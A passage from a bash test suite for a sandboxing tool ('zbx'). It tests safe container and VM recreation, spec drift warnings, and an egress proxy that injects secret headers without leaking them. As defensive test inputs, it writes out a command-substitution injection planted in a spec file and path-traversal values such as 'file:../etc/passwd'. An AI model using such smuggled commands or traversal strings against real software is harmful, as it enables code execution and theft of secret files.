if OUT_REC_IMG="$(cd "$REPO" && STATE_DIR="$SDIR26" STATE_LOG="$SLOG26" MISSING_IMAGE="localhost/missing:latest" ZBX_ENGINE="$STATE_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up --recreate --image localhost/missing:latest 2>&1)"; then
  fail "up --recreate should fail when target image is missing"
else
  assert_contains "$OUT_REC_IMG" "image 'localhost/missing:latest' not found" "up --recreate reports missing image"
  LOG26_IMG="$(cat "$SLOG26")"
  assert_not_contains "$LOG26_IMG" "CMD: rm -f" "up --recreate does not destroy existing box when target image is missing"
  if [[ -f "$SDIR26/zbx-demo-vp.exists" ]]; then
    ok "existing container remains intact after missing image on --recreate"
  else
    fail "existing container was wiped despite missing image"
  fi
fi

# Self-owned port on existing running box does not block --recreate
: > "$SLOG26"
if (cd "$REPO" && STATE_DIR="$SDIR26" STATE_LOG="$SLOG26" ZBX_ENGINE="$STATE_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up --recreate -p 5733 >/dev/null 2>&1); then
  ok "up --recreate succeeds when existing box itself owns the requested port"
else
  fail "up --recreate falsely conflicted with its own port"
fi

# Test 27: Tart spec metadata, drift warnings, --recreate, safety, dry-run, and down cleanup
TART_FAST_STUB="$TMP/tart-fast-stub"
cat > "$TART_FAST_STUB" <<'EOF'
#!/usr/bin/env bash
echo "TART: $*" >> "$TART_LOG"
case "$1" in
  list)
    if [[ "$*" == *"--format json"* ]]; then
      if [[ -f "$TART_RUNNING" ]]; then
        echo '[{"Name":"zbx-demo-vp","Running":true,"State":"running","Source":"local"}]'
      elif [[ -f "$TART_EXISTS" ]]; then
        echo '[{"Name":"zbx-demo-vp","Running":false,"State":"stopped","Source":"local"}]'
      else
        echo '[]'
      fi
    elif [[ "$*" == *"-q"* ]]; then
      [[ -f "$TART_EXISTS" ]] && echo "zbx-demo-vp"
    fi
    ;;
  clone)
    touch "$TART_EXISTS"
    ;;
  set)
    ;;
  run)
    touch "$TART_RUNNING"
    i=0
    while [[ -f "$TART_RUNNING" ]] && (( i < 25 )); do
      sleep 0.2
      i=$((i + 1))
    done
    ;;
  exec)
    shift
    [[ "${1:-}" == "-i" ]] && shift
    shift # vm name
    if [[ "${1:-}" == "true" ]]; then
      [[ -f "$TART_RUNNING" ]] && exit 0 || exit 1
    fi
    ;;
  stop)
    rm -f "$TART_RUNNING"
    ;;
  delete)
    rm -f "$TART_EXISTS" "$TART_RUNNING"
    ;;
esac
EOF
chmod +x "$TART_FAST_STUB"

TART_CACHE="$TMP/tart-cache"
TART_LOG27="$TMP/tart27.log"
TART_EX27="$TMP/tart27.exists"
TART_RUN27="$TMP/tart27.running"
TART_CFG27="$TMP/tartcfg27"
mkdir -p "$TART_CFG27/repos"
cat > "$TART_CFG27/repos/demo-vp.env" <<'EOF'
ENGINE="tart"
IMAGE="ghcr.io/cirruslabs/macos-sequoia-base:v1"
MEMORY="6g"
CPUS="4"
EOF
: > "$TART_LOG27"
(cd "$REPO" && ZBX_CACHE_DIR="$TART_CACHE" TART_LOG="$TART_LOG27" TART_EXISTS="$TART_EX27" TART_RUNNING="$TART_RUN27" ZBX_ENGINE="$TART_FAST_STUB" ZBX_CONFIG_DIR="$TART_CFG27" bash "$ZBX" up >/dev/null)
TART_SPEC_PATH="$TART_CACHE/tart-spec/zbx-demo-vp.spec"
if [[ -f "$TART_SPEC_PATH" ]]; then
  ok "tart up records host-side spec file under ZBX_CACHE_DIR/tart-spec"
else
  fail "tart up did not create spec file at $TART_SPEC_PATH"
fi
TART_SPEC_CONTENT="$(cat "$TART_SPEC_PATH")"
assert_contains "$TART_SPEC_CONTENT" "SPEC_HASH=" "tart spec records SPEC_HASH"
assert_contains "$TART_SPEC_CONTENT" "IMAGE=ghcr.io/cirruslabs/macos-sequoia-base:v1" "tart spec records IMAGE"
assert_contains "$TART_SPEC_CONTENT" "MEMORY=6g" "tart spec records MEMORY"
assert_contains "$TART_SPEC_CONTENT" "CPUS=4" "tart spec records CPUS"

# Matching Tart spec emits no drift warning
OUT_T_MATCH="$(cd "$REPO" && ZBX_CACHE_DIR="$TART_CACHE" TART_LOG="$TART_LOG27" TART_EXISTS="$TART_EX27" TART_RUNNING="$TART_RUN27" ZBX_ENGINE="$TART_FAST_STUB" ZBX_CONFIG_DIR="$TART_CFG27" bash "$ZBX" up 2>&1)"
assert_not_contains "$OUT_T_MATCH" "warning:" "matching tart spec produces no drift warning"

# Drifted Tart spec warns naming exact drifted fields
cat > "$TART_CFG27/repos/demo-vp.env" <<'EOF'
ENGINE="tart"
IMAGE="ghcr.io/cirruslabs/macos-sequoia-base:v2"
MEMORY="8g"
CPUS="6"
EOF
OUT_T_DRIFT="$(cd "$REPO" && ZBX_CACHE_DIR="$TART_CACHE" TART_LOG="$TART_LOG27" TART_EXISTS="$TART_EX27" TART_RUNNING="$TART_RUN27" ZBX_ENGINE="$TART_FAST_STUB" ZBX_CONFIG_DIR="$TART_CFG27" bash "$ZBX" up 2>&1)"
assert_contains "$OUT_T_DRIFT" "zbx: warning:" "drifted tart spec emits warning"
assert_contains "$OUT_T_DRIFT" "image (ghcr.io/cirruslabs/macos-sequoia-base:v1 -> ghcr.io/cirruslabs/macos-sequoia-base:v2)" "tart drift names image change"
assert_contains "$OUT_T_DRIFT" "memory (6g -> 8g)" "tart drift names memory change"
assert_contains "$OUT_T_DRIFT" "cpus (4 -> 6)" "tart drift names cpus change"
assert_contains "$OUT_T_DRIFT" "re-run with --recreate or run: zbx down --name demo-vp" "tart drift includes recreate fix hint"

# Tart spec file is parsed strictly (never sourced)
cat > "$TART_SPEC_PATH" <<EOF
SPEC_HASH=deadbeef
IMAGE=\$(touch $TMP/tart-spec-pwned)
MEMORY=6g
CPUS=4
EOF
(cd "$REPO" && ZBX_CACHE_DIR="$TART_CACHE" TART_LOG="$TART_LOG27" TART_EXISTS="$TART_EX27" TART_RUNNING="$TART_RUN27" ZBX_ENGINE="$TART_FAST_STUB" ZBX_CONFIG_DIR="$TART_CFG27" bash "$ZBX" up >/dev/null 2>&1)
if [[ -e "$TMP/tart-spec-pwned" ]]; then
  rm -f "$TMP/tart-spec-pwned"
  fail "tart spec file executed command!"
else
  ok "tart spec file is parsed strictly without executing shell syntax"
fi

# Missing Tart spec file warns clearly
rm -f "$TART_SPEC_PATH"
OUT_T_MISS="$(cd "$REPO" && ZBX_CACHE_DIR="$TART_CACHE" TART_LOG="$TART_LOG27" TART_EXISTS="$TART_EX27" TART_RUNNING="$TART_RUN27" ZBX_ENGINE="$TART_FAST_STUB" ZBX_CONFIG_DIR="$TART_CFG27" bash "$ZBX" up 2>&1)"
assert_contains "$OUT_T_MISS" "missing spec metadata" "missing tart spec file warns clearly"
assert_contains "$OUT_T_MISS" "re-run with --recreate or run: zbx down --name demo-vp" "missing tart spec warning includes recreate fix hint"

# Tart --recreate validates flags/image BEFORE destroying existing VM
: > "$TART_LOG27"
if (cd "$REPO" && ZBX_CACHE_DIR="$TART_CACHE" TART_LOG="$TART_LOG27" TART_EXISTS="$TART_EX27" TART_RUNNING="$TART_RUN27" ZBX_ENGINE="$TART_FAST_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up --recreate >/dev/null 2>&1); then
  fail "tart up --recreate without image should fail"
else
  TLOG27_BAD="$(cat "$TART_LOG27")"
  assert_not_contains "$TLOG27_BAD" "TART: delete" "tart --recreate does not delete VM when image is missing"
  if [[ -f "$TART_EX27" ]]; then
    ok "existing tart VM remains intact when --recreate validation fails"
  else
    fail "existing tart VM was deleted despite failed validation"
  fi
fi

# Tart --recreate stops, deletes, clones new image, updates spec file
: > "$TART_LOG27"
(cd "$REPO" && ZBX_CACHE_DIR="$TART_CACHE" TART_LOG="$TART_LOG27" TART_EXISTS="$TART_EX27" TART_RUNNING="$TART_RUN27" ZBX_ENGINE="$TART_FAST_STUB" ZBX_CONFIG_DIR="$TART_CFG27" bash "$ZBX" up --recreate >/dev/null)
TLOG27_REC="$(cat "$TART_LOG27")"
assert_contains "$TLOG27_REC" "TART: stop zbx-demo-vp" "tart --recreate stops existing VM"
assert_contains "$TLOG27_REC" "TART: delete zbx-demo-vp" "tart --recreate deletes existing VM"
assert_contains "$TLOG27_REC" "TART: clone ghcr.io/cirruslabs/macos-sequoia-base:v2 zbx-demo-vp" "tart --recreate clones new VM image"
assert_contains "$TLOG27_REC" "TART: set zbx-demo-vp --cpu 6 --memory 8192" "tart --recreate sets updated cpu and memory"
OUT_T_POST="$(cd "$REPO" && ZBX_CACHE_DIR="$TART_CACHE" TART_LOG="$TART_LOG27" TART_EXISTS="$TART_EX27" TART_RUNNING="$TART_RUN27" ZBX_ENGINE="$TART_FAST_STUB" ZBX_CONFIG_DIR="$TART_CFG27" bash "$ZBX" up 2>&1)"
assert_not_contains "$OUT_T_POST" "warning:" "tart VM matches updated spec after --recreate"

# Tart --recreate --dry-run emits stop, delete, then clone
OUT_T_DRY_REC="$(cd "$REPO" && ZBX_CONFIG_DIR="$TART_CFG27" bash "$ZBX" up --recreate --dry-run)"
T_STOP_LN="$(printf '%s\n' "$OUT_T_DRY_REC" | grep -nF "+ tart stop zbx-demo-vp" | head -n 1 | cut -d: -f1)"
T_DEL_LN="$(printf '%s\n' "$OUT_T_DRY_REC" | grep -nF "+ tart delete zbx-demo-vp" | head -n 1 | cut -d: -f1)"
T_CLONE_LN="$(printf '%s\n' "$OUT_T_DRY_REC" | grep -nF "+ tart clone ghcr.io/cirruslabs/macos-sequoia-base:v2 zbx-demo-vp" | head -n 1 | cut -d: -f1)"
if [[ -n "$T_STOP_LN" && -n "$T_DEL_LN" && -n "$T_CLONE_LN" ]] && (( T_STOP_LN < T_DEL_LN && T_DEL_LN < T_CLONE_LN )); then
  ok "tart --recreate --dry-run emits stop, delete, then clone"
else
  fail "tart --recreate --dry-run ordering wrong (stop=$T_STOP_LN, del=$T_DEL_LN, clone=$T_CLONE_LN)"
fi

# Tart down cleans up host-side spec file
(cd "$REPO" && ZBX_CACHE_DIR="$TART_CACHE" TART_LOG="$TART_LOG27" TART_EXISTS="$TART_EX27" TART_RUNNING="$TART_RUN27" ZBX_ENGINE="$TART_FAST_STUB" ZBX_CONFIG_DIR="$TART_CFG27" bash "$ZBX" down >/dev/null)
if [[ ! -e "$TART_SPEC_PATH" ]]; then
  ok "tart down removes host-side spec file"
else
  fail "tart down left behind spec file at $TART_SPEC_PATH"
fi


# ---------------------------------------------------------------------------
# Slice 4 tests: ALLOW_HOSTS, SECRET_HEADERS, egress proxy sidecar, zbx egress
# ---------------------------------------------------------------------------

# Test 21: ALLOW_HOSTS and SECRET_HEADERS profile validation
EGRESS_CFG="$TMP/egresscfg"
mkdir -p "$EGRESS_CFG/repos"

# Invalid ALLOW_HOSTS tokens must be rejected (including bare '*' in non-empty repo dir)
for bad_host in '*' '*.*' '*.' '*.com' 'https://github.com' 'github.com/path' 'github.com:443' 'user@github.com' 'evil;host' 'github.com.' 'a.*.com' '-bad.com' 'bad-.com' 'a..b.com'; do
  cat > "$EGRESS_CFG/repos/demo-vp.env" <<EOF
ALLOW_HOSTS="$bad_host"
EOF
  if (cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" up --dry-run >/dev/null 2>&1); then
    fail "ALLOW_HOSTS should reject invalid host: $bad_host"
  else
    ok "ALLOW_HOSTS rejects invalid host: $bad_host"
  fi
done

# Invalid SECRET_HEADERS rules must be rejected
for bad_sec in \
  '*.github.com|Authorization|bearer:env:GH_TOKEN' \
  'not-allowed.example|x-api-key|env:API_KEY' \
  'github.com|Host|env:API_KEY' \
  'github.com|host|env:API_KEY' \
  'github.com|Proxy-Authorization|env:API_KEY' \
  'github.com|Connection|env:API_KEY' \
  'github.com|Content-Length|env:API_KEY' \
  'github.com|Transfer-Encoding|env:API_KEY' \
  'github.com|Upgrade|env:API_KEY' \
  'github.com|TE|env:API_KEY' \
  'github.com|Keep-Alive|env:API_KEY' \
  'github.com|Bad_Header|env:API_KEY' \
  'github.com|x-api-key|env:123BAD' \
  'github.com|x-api-key|env:BAD-VAR' \
  'github.com|x-api-key|env:API_KEY|9BAD_WORKLOAD' \
  'github.com|x-api-key|file:../etc/passwd' \
  'github.com|x-api-key|file:/tmp/../secret' \
  'github.com|x-api-key|literal:supersecret' \
  'github.com|x-api-key|env:API_KEY|' \
  'github.com|x-api-key'; do
  cat > "$EGRESS_CFG/repos/demo-vp.env" <<EOF
ALLOW_HOSTS="github.com *.github.com"
SECRET_HEADERS="$bad_sec"
EOF
  if (cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" up --dry-run >/dev/null 2>&1); then
    fail "SECRET_HEADERS should reject invalid rule: $bad_sec"
  else
    ok "SECRET_HEADERS rejects invalid rule: $bad_sec"
  fi
done

# SECRET_HEADERS without ALLOW_HOSTS must fail fast
cat > "$EGRESS_CFG/repos/demo-vp.env" <<'EOF'
SECRET_HEADERS="api.anthropic.com|x-api-key|env:ANTHROPIC_API_KEY"
EOF
if (cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" up --dry-run >/dev/null 2>&1); then
  fail "SECRET_HEADERS without ALLOW_HOSTS should fail"
else
  ok "SECRET_HEADERS without ALLOW_HOSTS fails fast"
fi

# Duplicate host+header in SECRET_HEADERS must fail fast
cat > "$EGRESS_CFG/repos/demo-vp.env" <<'EOF'
ALLOW_HOSTS="api.anthropic.com"
SECRET_HEADERS="api.anthropic.com|x-api-key|env:KEY1 api.anthropic.com|X-Api-Key|env:KEY2"
EOF
if (cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" up --dry-run >/dev/null 2>&1); then
  fail "duplicate SECRET_HEADERS host+header should fail"
else
  ok "rejects duplicate SECRET_HEADERS host+header"
fi

# Wildcard ALLOW_HOSTS allows exact subdomain in SECRET_HEADERS, but rejects bare apex domain
cat > "$EGRESS_CFG/repos/demo-vp.env" <<'EOF'
ALLOW_HOSTS="*.github.com"
SECRET_HEADERS="api.github.com|Authorization|bearer:env:GH_TOKEN"
EOF
if (cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" up --dry-run >/dev/null 2>&1); then
  ok "wildcard ALLOW_HOSTS allows matching exact subdomain in SECRET_HEADERS"
else
  fail "wildcard ALLOW_HOSTS should allow api.github.com in SECRET_HEADERS"
fi

cat > "$EGRESS_CFG/repos/demo-vp.env" <<'EOF'
ALLOW_HOSTS="*.github.com"
SECRET_HEADERS="github.com|Authorization|bearer:env:GH_TOKEN"
EOF
if (cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" up --dry-run >/dev/null 2>&1); then
  fail "wildcard *.github.com must NOT match bare apex github.com in SECRET_HEADERS"
else
  ok "wildcard *.github.com rejects bare apex github.com in SECRET_HEADERS"
fi

# file:~/... tilde expansion and default workload env var (without 4th field)
mkdir -p "$TMP/tilde-sec-home/.secrets"
printf 'tilde-secret-value\n' > "$TMP/tilde-sec-home/.secrets/api.tok"
chmod 600 "$TMP/tilde-sec-home/.secrets/api.tok"
cat > "$EGRESS_CFG/repos/demo-vp.env" <<'EOF'
ALLOW_HOSTS="api.anthropic.com"
SECRET_HEADERS="api.anthropic.com|x-api-key|file:~/.secrets/api.tok"
EOF
OUT_TILDE_DRY="$(cd "$REPO" && HOME="$TMP/tilde-sec-home" ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" up --dry-run)"
assert_contains "$OUT_TILDE_DRY" "-e ZBX_SECRET_X_API_KEY=zbx-proxy-placeholder" "file: secret without workload-env derives default ZBX_SECRET_<HEADER> placeholder"
assert_not_contains "$OUT_TILDE_DRY" "tilde-secret-value" "file:~/... dry-run never leaks secret"

# Test 22: Tart and NETWORK=none compatibility checks
cat > "$EGRESS_CFG/repos/demo-vp.env" <<'EOF'
ENGINE="tart"
IMAGE="ghcr.io/cirruslabs/macos-sequoia-base:latest"
ALLOW_HOSTS="github.com"
EOF
if OUT_TART_EGRESS="$(cd "$REPO" && ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" up --dry-run 2>&1)"; then
  fail "tart should reject ALLOW_HOSTS"
else
  assert_contains "$OUT_TART_EGRESS" "tart engine does not support ALLOW_HOSTS / SECRET_HEADERS egress proxy yet" "tart rejects ALLOW_HOSTS with clear message"
fi

cat > "$EGRESS_CFG/repos/demo-vp.env" <<'EOF'
ENGINE="tart"
IMAGE="ghcr.io/cirruslabs/macos-sequoia-base:latest"
SECRET_HEADERS="github.com|Authorization|bearer:env:GH_TOKEN"
EOF
if OUT_TART_SEC="$(cd "$REPO" && ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" up --dry-run 2>&1)"; then
  fail "tart should reject SECRET_HEADERS"
else
  assert_contains "$OUT_TART_SEC" "tart engine does not support ALLOW_HOSTS / SECRET_HEADERS egress proxy yet" "tart rejects SECRET_HEADERS with clear message"
fi

cat > "$EGRESS_CFG/repos/demo-vp.env" <<'EOF'
NETWORK="none"
ALLOW_HOSTS="github.com"
EOF
if OUT_NET_NONE="$(cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" up --dry-run 2>&1)"; then
  fail "NETWORK=none + ALLOW_HOSTS should fail"
else
  assert_contains "$OUT_NET_NONE" "ALLOW_HOSTS cannot be combined with --network none" "rejects NETWORK=none combined with ALLOW_HOSTS"
fi

cat > "$EGRESS_CFG/repos/demo-vp.env" <<'EOF'
ALLOW_HOSTS="github.com"
EOF
if OUT_CLI_NONE="$(cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" up --network none --dry-run 2>&1)"; then
  fail "up --network none + ALLOW_HOSTS should fail"
else
  assert_contains "$OUT_CLI_NONE" "ALLOW_HOSTS cannot be combined with --network none" "rejects CLI --network none combined with ALLOW_HOSTS"
fi

# Test 23: compute_egress_spec_canonical is deterministic, sorted, and never leaks secrets
sed '$d' "$ZBX" > "$TMP/zbx_egress_lib.sh"
CANON_A="$(SUPER_SECRET_KEY="NEVER_LEAK_THIS_VALUE" bash -c "
  source '$TMP/zbx_egress_lib.sh'
  compute_egress_spec_canonical '*.npmjs.org API.Anthropic.com github.com' \
    'api.anthropic.com|X-Api-Key|env:SUPER_SECRET_KEY github.com|Authorization|bearer:file:~/.secrets/gh|GH_TOKEN'
")"
CANON_B="$(SUPER_SECRET_KEY="DIFFERENT_SECRET_VALUE" bash -c "
  source '$TMP/zbx_egress_lib.sh'
  compute_egress_spec_canonical 'github.com api.anthropic.com *.npmjs.org' \
    'github.com|authorization|bearer:file:~/.secrets/gh|GH_TOKEN API.Anthropic.com|x-api-key|env:SUPER_SECRET_KEY'
")"
if [[ -n "$CANON_A" && "$CANON_A" == "$CANON_B" ]]; then
  ok "compute_egress_spec_canonical is order- and case-independent"
else
  fail "compute_egress_spec_canonical mismatch: '$CANON_A' vs '$CANON_B'"
fi
assert_not_contains "$CANON_A" "NEVER_LEAK_THIS_VALUE" "compute_egress_spec_canonical never includes secret values"
assert_contains "$CANON_A" "allow_hosts=*.npmjs.org,api.anthropic.com,github.com" "compute_egress_spec_canonical sorts ALLOW_HOSTS"
assert_contains "$CANON_A" "api.anthropic.com|x-api-key|env:SUPER_SECRET_KEY|SUPER_SECRET_KEY" "compute_egress_spec_canonical includes non-secret rule descriptor"

# Test 24: Dry-run topology with ALLOW_HOSTS + SECRET_HEADERS + PORTS
SECRET_FILE="$TMP/test-secret.token"
printf 'top-secret-file-token-999\n' > "$SECRET_FILE"
chmod 600 "$SECRET_FILE"

cat > "$EGRESS_CFG/repos/demo-vp.env" <<EOF
PORTS="5733"
ALLOW_HOSTS="api.anthropic.com *.npmjs.org api.openai.com"
SECRET_HEADERS="api.anthropic.com|x-api-key|env:TEST_ANTHROPIC_KEY api.openai.com|Authorization|bearer:file:$SECRET_FILE|OPENAI_API_KEY"
EOF
OUT_DRY="$(cd "$REPO" && TEST_ANTHROPIC_KEY="sk-ant-real-secret-do-not-leak" ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" up --dry-run)"
assert_contains "$OUT_DRY" "network create --internal --label zbx=true --label zbx.name=demo-vp zbx-net-demo-vp" "creates internal network zbx-net-<name>"
assert_contains "$OUT_DRY" "--name zbx-proxy-demo-vp" "creates proxy sidecar zbx-proxy-<name>"
assert_contains "$OUT_DRY" "--network bridge --memory 256m --cpus 1 --read-only" "locks down proxy sidecar resources and read-only rootfs"
assert_contains "$OUT_DRY" "/run/zbx:rw,nosuid,nodev,noexec," "mounts /run/zbx tmpfs with nosuid,nodev,noexec"
assert_contains "$OUT_DRY" "--label zbx.role=proxy" "labels proxy sidecar with zbx.role=proxy"
assert_contains "$OUT_DRY" "network connect zbx-net-demo-vp zbx-proxy-demo-vp" "connects proxy sidecar to internal network"
assert_contains "$OUT_DRY" "cat > /run/zbx/egress_proxy.py" "delivers proxy script via stdin exec"
assert_contains "$OUT_DRY" "umask 077 && cat > /run/zbx/config.json" "delivers config.json via stdin exec with umask 077"
assert_contains "$OUT_DRY" "exec -d zbx-proxy-demo-vp python3 /run/zbx/egress_proxy.py /run/zbx/config.json" "starts proxy daemon inside sidecar"
assert_contains "$OUT_DRY" "--name zbx-demo-vp --hostname demo-vp --network zbx-net-demo-vp" "attaches workload strictly to internal network"
assert_contains "$OUT_DRY" "-e HTTP_PROXY=http://zbx-proxy-demo-vp:8080" "sets HTTP_PROXY on workload"
assert_contains "$OUT_DRY" "-e HTTPS_PROXY=http://zbx-proxy-demo-vp:8080" "sets HTTPS_PROXY on workload"
assert_contains "$OUT_DRY" "-e http_proxy=http://zbx-proxy-demo-vp:8080" "sets lowercase http_proxy on workload"
assert_contains "$OUT_DRY" "-e https_proxy=http://zbx-proxy-demo-vp:8080" "sets lowercase https_proxy on workload"
assert_contains "$OUT_DRY" "NO_PROXY=localhost,127.0.0.1,::1,zbx-proxy-demo-vp" "sets NO_PROXY including proxy sidecar"
assert_contains "$OUT_DRY" "-e ZBX_SECRET_GATEWAY=http://zbx-proxy-demo-vp:8081" "sets ZBX_SECRET_GATEWAY on workload"
assert_contains "$OUT_DRY" "-e TEST_ANTHROPIC_KEY=zbx-proxy-placeholder" "injects placeholder env var for env: secret"
assert_contains "$OUT_DRY" "-e OPENAI_API_KEY=zbx-proxy-placeholder" "injects placeholder env var for file: secret"
assert_contains "$OUT_DRY" "127.0.0.1:5733:5733" "preserves loopback-only port binding"
assert_not_contains "$OUT_DRY" " -v " "egress topology never emits -v host mount"
assert_not_contains "$OUT_DRY" "--mount" "egress topology never emits --mount"
assert_not_contains "$OUT_DRY" "sk-ant-real-secret-do-not-leak" "dry-run never leaks env secret value"
assert_not_contains "$OUT_DRY" "top-secret-file-token-999" "dry-run never leaks file secret value"

# Test 25: Live stub secret delivery verifies ps/argv safety and exact config.json over stdin
SEC_STUB="$TMP/podman-egress-stub"
cat > "$SEC_STUB" <<'EOF'
#!/usr/bin/env bash
printf 'ARGV: %s\n' "$*" >> "${EGRESS_ARGV_LOG:-/dev/null}"
case "$1" in
  machine)
    echo "running"
    exit 0
    ;;
  image)
    exit 0
    ;;
  container)
    if [[ "$2" == "exists" ]]; then
      [[ -f "$EGRESS_STATE_DIR/c-$3" ]] && exit 0 || exit 1
    fi
    ;;
  network)
    case "$2" in
      exists)
        [[ -f "$EGRESS_STATE_DIR/n-$3" ]] && exit 0 || exit 1
        ;;
      create)
        net=""
        for net in "$@"; do :; done
        touch "$EGRESS_STATE_DIR/n-$net"
        exit 0
        ;;
      connect)
        exit 0
        ;;
      rm)
        rm -f "$EGRESS_STATE_DIR/n-$3"
        exit 0
        ;;
    esac
    ;;
  run)
    # Extract --name value
    cname=""
    prev=""
    for a in "$@"; do
      if [[ "$prev" == "--name" ]]; then cname="$a"; break; fi
      prev="$a"
    done
    if [[ "${FAIL_WORKLOAD_RUN:-0}" == "1" && "$cname" == "zbx-demo-vp" ]]; then
      echo "simulated workload run failure" >&2
      exit 125
    fi
    touch "$EGRESS_STATE_DIR/c-$cname"
    touch "$EGRESS_STATE_DIR/r-$cname"
    exit 0
    ;;
  inspect)
    cname=""
    for cname in "$@"; do :; done
    if [[ -f "$EGRESS_STATE_DIR/r-$cname" ]]; then
      echo "true"
    else
      echo "false"
    fi
    exit 0
    ;;
  start)
    touch "$EGRESS_STATE_DIR/r-$2"
    exit 0
    ;;
  rm)
    cname=""
    for cname in "$@"; do :; done
    rm -f "$EGRESS_STATE_DIR/c-$cname" "$EGRESS_STATE_DIR/r-$cname"
    exit 0
    ;;
  exec)
    if [[ "$2" == "-i" && "$*" == *"config.json"* ]]; then
      cat > "$EGRESS_CAPTURED_CONFIG"
      exit 0
    fi
    if [[ "$2" == "-i" && "$*" == *"egress_proxy.py"* ]]; then
      cat > "$EGRESS_CAPTURED_SCRIPT"
      exit 0
    fi
    if [[ "$*" == *"cat /run/zbx/egress.log"* ]]; then
      cat "$EGRESS_LOG_FILE" 2>/dev/null || true
      exit 0
    fi
    if [[ "$*" == *": > /run/zbx/egress.log"* ]]; then
      : > "$EGRESS_LOG_FILE"
      exit 0
    fi
    exit 0
    ;;
  ps)
    exit 0
    ;;
esac
exit 0
EOF
chmod +x "$SEC_STUB"

mkdir -p "$TMP/estate"
: > "$TMP/egress-argv.log"
rm -f "$TMP/captured-config.json" "$TMP/captured-proxy.py"

# Also verify group/world-readable file warning + special chars in env secret
chmod 644 "$SECRET_FILE"
SPECIAL_SECRET='sk-ant-"quoted"\slash$dollar'\''tick'
OUT_LIVE_UP="$(cd "$REPO" && \
  TEST_ANTHROPIC_KEY="$SPECIAL_SECRET" \
  EGRESS_STATE_DIR="$TMP/estate" \
  EGRESS_ARGV_LOG="$TMP/egress-argv.log" \
  EGRESS_CAPTURED_CONFIG="$TMP/captured-config.json" \
  EGRESS_CAPTURED_SCRIPT="$TMP/captured-proxy.py" \
  ZBX_ENGINE="$SEC_STUB" \
  ZBX_CONFIG_DIR="$EGRESS_CFG" \
  bash "$ZBX" up 2>&1)"
chmod 600 "$SECRET_FILE"

assert_contains "$OUT_LIVE_UP" "group/world-readable" "warns when secret file is group/world-readable"
assert_contains "$OUT_LIVE_UP" "proxy=zbx-proxy-demo-vp" "live up reports proxy sidecar ready"

ARGV_LOG_CONTENT="$(cat "$TMP/egress-argv.log")"
assert_not_contains "$ARGV_LOG_CONTENT" "$SPECIAL_SECRET" "real env secret NEVER appears in engine CLI argv"
assert_not_contains "$ARGV_LOG_CONTENT" "top-secret-file-token-999" "real file secret NEVER appears in engine CLI argv"
assert_contains "$ARGV_LOG_CONTENT" "TEST_ANTHROPIC_KEY=zbx-proxy-placeholder" "workload receives placeholder for env secret"
assert_contains "$ARGV_LOG_CONTENT" "OPENAI_API_KEY=zbx-proxy-placeholder" "workload receives placeholder for file secret"

if [[ -s "$TMP/captured-proxy.py" ]]; then
  ok "proxy script delivered via stdin to sidecar"
else
  fail "proxy script was not delivered to sidecar"
fi

# Verify captured config.json parses cleanly and has exact unmangled secrets
if python3 -c '
import json, sys
cfg = json.load(open(sys.argv[1]))
assert cfg["allow_hosts"] == ["api.anthropic.com", "*.npmjs.org", "api.openai.com"], cfg["allow_hosts"]
assert cfg["secret_headers"]["api.anthropic.com"] == [{"header": "x-api-key", "value": sys.argv[2]}], cfg["secret_headers"]
assert cfg["secret_headers"]["api.openai.com"] == [{"header": "Authorization", "value": "Bearer top-secret-file-token-999"}], cfg["secret_headers"]
assert cfg["placeholder"] == "zbx-proxy-placeholder"
' "$TMP/captured-config.json" "$SPECIAL_SECRET"; then
  ok "config.json delivered over stdin has valid JSON, exact special-char env secret, and Bearer file secret with stripped newline"
else
  fail "captured config.json did not match expected structure/values"
fi

# Missing host env var must fail fast BEFORE creating network or containers
mkdir -p "$TMP/estate-missing"
: > "$TMP/egress-missing-argv.log"
if (cd "$REPO" && \
    unset TEST_ANTHROPIC_KEY; \
    EGRESS_STATE_DIR="$TMP/estate-missing" \
    EGRESS_ARGV_LOG="$TMP/egress-missing-argv.log" \
    ZBX_ENGINE="$SEC_STUB" \
    ZBX_CONFIG_DIR="$EGRESS_CFG" \
    bash "$ZBX" up >/dev/null 2>&1); then
  fail "missing host env var for SECRET_HEADERS should fail"
else
  MLOG="$(cat "$TMP/egress-missing-argv.log")"
  assert_not_contains "$MLOG" "network create" "missing host secret fails fast before creating network"
fi

# Live file:~/... secret expands $HOME on host, injects placeholder env, and strips trailing newline
mkdir -p "$TMP/estate-tilde"
: > "$TMP/egress-tilde-argv.log"
cat > "$EGRESS_CFG/repos/tilde-box.env" <<'EOF'
ALLOW_HOSTS="api.anthropic.com"
SECRET_HEADERS="api.anthropic.com|x-api-key|file:~/.secrets/api.tok"
EOF
(cd "$REPO" && \
  HOME="$TMP/tilde-sec-home" \
  EGRESS_STATE_DIR="$TMP/estate-tilde" \
  EGRESS_ARGV_LOG="$TMP/egress-tilde-argv.log" \
  EGRESS_CAPTURED_CONFIG="$TMP/captured-tilde-config.json" \
  EGRESS_CAPTURED_SCRIPT="$TMP/captured-tilde-proxy.py" \
  ZBX_ENGINE="$SEC_STUB" \
  ZBX_CONFIG_DIR="$EGRESS_CFG" \
  bash "$ZBX" up --name tilde-box >/dev/null)
TILDE_ARGV="$(cat "$TMP/egress-tilde-argv.log")"
